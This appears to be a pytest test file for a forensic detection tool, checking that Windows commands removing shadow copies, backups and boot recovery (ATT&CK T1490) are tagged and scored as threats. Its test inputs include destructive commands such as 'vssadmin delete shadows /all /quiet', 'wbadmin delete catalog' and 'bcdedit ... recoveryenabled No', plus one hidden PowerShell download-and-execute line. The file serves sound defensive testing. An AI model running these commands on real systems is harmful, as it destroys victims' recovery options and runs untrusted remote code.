"""Inhibit System Recovery (ATT&CK T1490): shadow copies, backups and Windows recovery removed.

The commands mirror the atomic tests replayed in public training corpora (vssadmin, wmic,
wbadmin, bcdedit, PowerShell Win32_ShadowCopy); hosts and users are synthetic.
"""
from __future__ import annotations

import pytest

from app.analysis.command_line import assess_command
from app.ingest.normalizer import _apply_suspicious_tags, base_document
from app.workers import tasks


@pytest.mark.parametrize(
    ("command", "key", "severity"),
    [
        ("vssadmin  delete shadows /all /quiet", "system_recovery_deleted", "high"),
        ('"C:\\WINDOWS\\system32\\cmd.exe" /c "vssadmin delete shadows /all /quiet"', "system_recovery_deleted", "high"),
        ("C:\\Windows\\System32\\vssadmin.exe Delete Shadows /For=C: /Oldest", "system_recovery_deleted", "high"),
        ("wmic  shadowcopy delete /nointeractive", "system_recovery_deleted", "high"),
        ("WMIC.exe /namespace:\\\\root\\cimv2 shadowcopy where \"ID!=''\" delete", "system_recovery_deleted", "high"),
        ("powershell -c \"Get-WmiObject Win32_Shadowcopy | ForEach-Object {$_.Delete();}\"", "system_recovery_deleted", "high"),
        ("powershell Get-CimInstance Win32_ShadowCopy | Remove-CimInstance", "system_recovery_deleted", "high"),
        ("wbadmin  delete catalog -quiet", "system_recovery_deleted", "high"),
        ("wbadmin delete systemstatebackup -keepVersions:0", "system_recovery_deleted", "high"),
        ("bcdedit /set {default} recoveryenabled No", "system_recovery_deleted", "high"),
        ("bcdedit.exe /set {default} bootstatuspolicy ignoreallfailures", "system_recovery_deleted", "high"),
        ("reagentc.exe /disable", "system_recovery_deleted", "high"),
        ("diskshadow /s script.txt & echo delete shadows all", "system_recovery_deleted", "high"),
        ("vssadmin  resize shadowstorage /for=C: /on=C: /maxsize=401MB", "shadow_storage_shrunk", "medium"),
    ],
)
def test_recovery_removal_is_named(command: str, key: str, severity: str) -> None:
    assessment = assess_command(command)
    match = next((m for m in assessment.matches if m.key == key), None)
    assert match is not None
    assert match.severity == severity
    assert {"impact", "inhibit_system_recovery"} <= set(assessment.tags)


@pytest.mark.parametrize(
    "command",
    [
        "vssadmin list shadows",
        "vssadmin list shadowstorage",
        "wmic shadowcopy list brief",
        "wbadmin start backup -backupTarget:E: -include:C: -quiet",
        "wbadmin get versions",
        "bcdedit /enum",
        "bcdedit /set {default} recoveryenabled Yes",
        "reagentc /info",
        "notepad delete-shadows-notes.txt",
    ],
)
def test_reading_or_making_backups_is_not_flagged(command: str) -> None:
    assessment = assess_command(command)
    assert "inhibit_system_recovery" not in assessment.tags


def _process_event(command: str) -> dict:
    row = {
        "EventID": 4688,
        "Channel": "Security",
        "Provider": "Microsoft-Windows-Security-Auditing",
        "TimeCreated": "2024-03-01T10:00:00Z",
        "Computer": "WS01.example.test",
        "NewProcessName": "C:\\Windows\\System32\\vssadmin.exe",
        "CommandLine": command,
    }
    doc = base_document("case-1", "ev-1", "art-1", row, {"artifact_type": "process"})
    doc.setdefault("process", {})["command_line"] = command
    doc["process"]["path"] = row["NewProcessName"]
    doc["event"]["type"] = "process_start"
    doc["event"]["category"] = "process"
    return _apply_suspicious_tags(doc)


def test_process_event_becomes_a_high_detection() -> None:
    doc = _process_event("vssadmin  delete shadows /all /quiet")
    assert doc["risk_score"] >= 80
    assert {"impact", "inhibit_system_recovery", "command_tradecraft"} <= set(doc["tags"])
    detection = tasks._builtin_detection_from_document(doc)
    assert detection is not None and detection[0] == "inhibit_system_recovery_command"
    assert detection[1] == "Inhibit System Recovery"


def test_shrinking_shadow_storage_is_a_medium_detection() -> None:
    doc = _process_event("vssadmin resize shadowstorage /for=C: /on=C: /maxsize=401MB")
    assert 50 <= doc["risk_score"] < 80
    detection = tasks._builtin_detection_from_document(doc)
    assert detection is not None and detection[0] == "inhibit_system_recovery_command"


def test_rule_can_be_disabled(monkeypatch: pytest.MonkeyPatch) -> None:
    doc = _process_event("wmic shadowcopy delete /nointeractive")
    monkeypatch.setattr(tasks, "load_builtin_detection_overrides", lambda: {"disabled_rules": ["inhibit_system_recovery_command"]})
    assert tasks._builtin_detection_from_document(doc) is None


# -- raw EVTX (EvtxECmd) ----------------------------------------------------------------------------


def _evtxecmd_process_docs(tmp_path, commands: list[str]) -> list[dict]:
    """4688 records as EvtxECmd writes them: raw EVTX files are converted to this CSV first."""
    import csv
    import json

    from app.ingest.eztools.evtxecmd import parse_evtxecmd_file

    columns = ["RecordNumber", "TimeCreated", "EventId", "Provider", "Channel", "Computer", "MapDescription", "UserName", "PayloadData1", "ExecutableInfo", "Payload"]
    path = tmp_path / "EvtxECmd_Output.csv"
    with path.open("w", newline="", encoding="utf-8") as handle:
        writer = csv.DictWriter(handle, fieldnames=columns)
        writer.writeheader()
        for index, command in enumerate(commands, start=1):
            data = {"NewProcessName": "C:\\Windows\\System32\\vssadmin.exe", "ParentProcessName": "C:\\Windows\\System32\\cmd.exe", "CommandLine": command, "SubjectUserName": "someone"}
            payload = json.dumps({"EventData": {"Data": [{"@Name": key, "#text": value} for key, value in data.items()]}})
            writer.writerow({
                "RecordNumber": index, "TimeCreated": "2024-03-01 08:00:00", "EventId": 4688,
                "Provider": "Microsoft-Windows-Security-Auditing", "Channel": "Security", "Computer": "WS01",
                "ExecutableInfo": command, "Payload": payload,
            })
    return parse_evtxecmd_file("case", "evidence", "artifact", path, {"artifact_type": "evtx", "parser": "zimmerman", "source_path": path.name})


def test_raw_evtx_process_event_is_classified(tmp_path) -> None:
    """Raw EVTX goes through EvtxECmd's normalizer, which used to skip command-line tradecraft."""
    deleted, listed = _evtxecmd_process_docs(tmp_path, ["vssadmin  delete shadows /all /quiet", "vssadmin list shadows"])
    assert deleted["process"]["command_line"] == "vssadmin  delete shadows /all /quiet"
    assert {"inhibit_system_recovery", "command_tradecraft", "suspicious_command"} <= set(deleted["tags"])
    assert deleted["risk_score"] >= 80 and deleted["event"]["severity"] == "high"
    assert deleted["event"]["timeline_include"] is True
    assert any("Shadow copies" in reason for reason in deleted["suspicious_reasons"])
    detection = tasks._builtin_detection_from_document(deleted)
    assert detection is not None and detection[0] == "inhibit_system_recovery_command"
    assert "command_tradecraft" not in listed["tags"]
    assert listed["risk_score"] == 0


def test_raw_evtx_other_tradecraft_is_classified_too(tmp_path) -> None:
    (doc,) = _evtxecmd_process_docs(tmp_path, ['powershell -w h -c "iwr http://192.0.2.5/a.ps1 | iex"'])
    detection = tasks._builtin_detection_from_document(doc)
    assert detection is not None and detection[0] == "download_and_execute_command"
